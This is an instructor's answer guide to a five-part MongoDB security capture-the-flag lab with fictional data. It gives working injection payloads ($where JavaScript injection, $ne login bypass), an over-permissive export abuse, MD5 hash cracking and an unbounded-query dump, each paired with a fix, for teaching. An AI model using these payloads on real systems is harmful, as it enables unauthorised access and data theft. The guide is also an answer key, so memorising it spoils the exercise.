# MongoDB Security CTF: Professor's Solution Guide (server version)

**Contains all answers. Do not give this file to players.**

This guide is for the version running on the lab server. It has five challenges, and each one hides a
flag shaped like `CTF{...}`, with 24 characters (0-9 and a-f) between the braces. The data is fictional.

Each challenge matches the experiment with the same number in the MongoDB security lab (`mongo-lab`).

> **Which version is this?** In this version the home page lists the five endpoints but does **not**
> link to pages called `/c1` to `/c5`. Challenges 1, 3 and 5 are solved by opening a web address;
> challenges 2 and 4 need a short command, because they send a login. If the home page links to five
> challenge pages, you have the newer browser version instead, and `SOLUTIONS-PROF.md` matches that.

| # | Challenge | Weakness | How you solve it |
|---|---|---|---|
| 1 | Hidden products | JavaScript injection (`$where`) | Open a crafted search address |
| 2 | Front door | NoSQL operator injection | Send a login with `{"$ne": null}` |
| 3 | The whole cabinet | Database login with too many permissions | Open the export address for the secret database |
| 4 | Stored in the clear | Leaked, weak password hash | Read a hash, crack it, send a login |
| 5 | No limits | Query without a maximum size | Open the orders address with limit `0` |

---

## Before you start

1. **Get access to the game.** It is not on the public internet, so you need an SSH account on the
   server. Run this on your own computer, with your username and the server's address filled in, and
   leave the window open while you play:

   ```text
   ssh -L 5001:127.0.0.1:5001 <username>@<server-address> -N
   ```

   It prints nothing while it is working. Press Ctrl+C when you are finished.
2. Open `http://127.0.0.1:5001` in your browser. You should see the five challenges listed.

**About the flags:** they are random, set when the game is installed or reseeded, so this guide shows
where each flag appears, not its value. The steps stay the same.

**Checking a flag:** copy the whole flag, including `CTF{` and `}`, into the **Check a flag** box on
the home page and press **Check**. It answers "Correct!".

---

## Two ways to send a login (needed for challenges 2 and 4)

Challenges 1, 3 and 5 are just web addresses you open in the browser. Challenges 2 and 4 send a login,
which a plain address cannot do. Use either method below. **The browser console is easiest and needs
nothing installed.**

**A. Browser console (any computer).** On the game page, press **F12**, open the **Console** tab, paste
the command for that challenge (given later), and press Enter. The result prints just below.

**B. Command line.** Use `curl` on Linux or macOS, or `Invoke-RestMethod` in Windows PowerShell. Both
forms are given with each challenge.

---

## 1. Hidden products

**Goal:** make a public product search show an unreleased product.

1. A normal search returns only public products and no flag:

   ```text
   http://127.0.0.1:5001/c1/search?q=laptops
   ```

2. Open this address instead (the odd-looking text is the attack, already web-safe):

   ```text
   http://127.0.0.1:5001/c1/search?q=%27)%20%7C%7C%20true%20%7C%7C%20(%27
   ```

   The plain text, before it is made web-safe, is: `') || true || ('`
3. The count jumps to 50, which is every product. Find the product `laptops model 150`. The flag is in
   its `internal_note`:

   ```text
   "internal_note": "Unreleased - CTF{...}"
   ```

**Why it works:** the app pastes the search text into JavaScript that the database runs. The input
closes the text early and adds `|| true`, so the condition is true for every product:

```js
this.status == 'public' && this.name.includes('') || true || ('')
```

**Fix:** do not build code from user input. Use an ordinary query with escaped text, and turn off
server-side JavaScript in MongoDB.

---

## 2. Front door

**Goal:** log in as an administrator without knowing a password.

This sends a login, so use one of the two methods above.

**Browser console:**

```js
fetch("/c2/login", {method:"POST", headers:{"Content-Type":"application/json"},
  body: JSON.stringify({username:{$ne:null}, password:{$ne:null}})}).then(r=>r.json()).then(console.log)
```

**curl (Linux / macOS)** — use single quotes so `$ne` is sent as written:

```text
curl -s -X POST http://127.0.0.1:5001/c2/login -H "Content-Type: application/json" -d '{"username":{"$ne":null},"password":{"$ne":null}}'
```

**PowerShell (Windows):**

```text
Invoke-RestMethod -Uri http://127.0.0.1:5001/c2/login -Method Post -ContentType 'application/json' -Body '{"username":{"$ne":null},"password":{"$ne":null}}'
```

**Result:** you are logged in as `charlotte1`, with the role `admin`. The flag is in `admin_note`:

```text
"admin_note": "Quarterly access review complete. CTF{...}"
```

**Why it works:** the app puts the JSON values straight into the database query. `$ne` means "not
equal", so the query asks for any user whose username and password exist and are not null. That matches
every user, and the first one returned is an administrator.

**Fix:** accept only text for both fields, look the user up by username, then check the password
against a secure hash.

---

## 3. The whole cabinet

**Goal:** use a product export tool to read a confidential HR database.

1. The default export returns only the shop's 30 products and no flag:

   ```text
   http://127.0.0.1:5001/c3/export
   ```

2. The export lets you name any database and collection. The shop's login can also reach a hidden HR
   database, `ctf_c3_secret`, with a collection `employees`. Open this address:

   ```text
   http://127.0.0.1:5001/c3/export?db=ctf_c3_secret&collection=employees
   ```

3. You get 8 employee records. The flag is in the `hr_note` of the first one, Charlotte Bauer:

   ```text
   "hr_note": "Confidential payroll export token: CTF{...}"
   ```

**Why it works:** two mistakes combine. The tool lets the user choose any database, and the shop's
database login is allowed to read HR data it never needs.

**Fix:** give the login access to the shop database only, and let the tool export only approved
collections.

**To see that the challenges are separated:** open
`http://127.0.0.1:5001/c3/export?db=ctf_c1&collection=products`. The database refuses with a
"not authorized" error, because this login cannot reach another challenge's data.

---

## 4. Stored in the clear

**About the title:** the password is stored as an MD5 hash, not as plain text. For a common password,
an unsalted MD5 hash protects it hardly better than plain text would.

**Goal:** recover a customer's password from a leaked hash and log in as them.

1. Open this profile address. It returns the whole account record, including the password hash:

   ```text
   http://127.0.0.1:5001/c4/profile?username=isabella7
   ```

   You will see:

   ```text
   "password_md5": "0571749e2ac330a7455809c6b0e7af90"
   ```

   The profile does not contain the flag.
2. Find the password behind that hash. This happens outside the game, for example with an online MD5
   lookup or a list of common passwords. The answer is `sunshine`. To confirm it:

   ```text
   python -c "import hashlib; print(hashlib.md5(b'sunshine').hexdigest())"
   ```

   It prints the same hash.
3. Log in with that password, using one of the two methods above.

   **Browser console:**

   ```js
   fetch("/c4/login", {method:"POST", headers:{"Content-Type":"application/json"},
     body: JSON.stringify({username:"isabella7", password:"sunshine"})}).then(r=>r.json()).then(console.log)
   ```

   **curl (Linux / macOS):**

   ```text
   curl -s -X POST http://127.0.0.1:5001/c4/login -H "Content-Type: application/json" -d '{"username":"isabella7","password":"sunshine"}'
   ```

   **PowerShell (Windows):**

   ```text
   Invoke-RestMethod -Uri http://127.0.0.1:5001/c4/login -Method Post -ContentType 'application/json' -Body '{"username":"isabella7","password":"sunshine"}'
   ```

4. The flag is in the `flag` field of the reply:

   ```text
   "flag": "CTF{...}"
   ```

**How a player finds the right customer:** every profile leaks a hash, but only this customer uses a
common password. The others are random, so a list of common passwords will not match them. (The
usernames are `charlotte1`, `lucas2`, and so on; `isabella7` is the one that cracks.)

**Why it works:** the profile returns the whole database record, including the hash. MD5 is very fast
and is used here without a salt, so common passwords are easy to recover.

**Fix:** return only the fields the page needs, and store passwords with a slow, salted method such
as Argon2id.

---

## 5. No limits

**Goal:** find one note hidden among 50,000 orders.

1. A normal request returns 20 orders and no note:

   ```text
   http://127.0.0.1:5001/c5/orders?limit=20
   ```

2. Open the same address with the limit set to `0`:

   ```text
   http://127.0.0.1:5001/c5/orders?limit=0
   ```

3. The count is now 50000, and the flag is in `note`:

   ```text
   "note": "archived order note: CTF{...}"
   ```

**Why it works:** in MongoDB a limit of `0` means "no limit", and the app accepts it. One small
request makes the server read and return everything. That exposes data, and on an unprotected server
many such requests could cause an overload.

**Fix:** enforce a maximum number of results and reject `0`. That is what stops this attack. A query
time limit and an index on the customer field are useful extra protection against slow queries, but
they would not have kept the note hidden.

> **Note:** this server version has no query time limit, so a very large request is served in full.
> The newer browser version adds a 10-second limit and allows only two large requests at once.

---

## If something does not work

| What you see | What to do |
|---|---|
| "Not correct" | Copy the flag again with `CTF{` and `}`, and check that it came from this installation. |
| A blank page or an error after opening an address | Check the address was copied in full, including everything after the `?`. |
| Nothing happens in the console (challenge 2 or 4) | Make sure you are on the game page, on the **Console** tab, and that you pressed Enter. |
| `curl` on Windows mangles the quotes | Use the PowerShell command or the browser console instead. |
| The page does not open at all | Check the game is running and the SSH tunnel window is still open. |
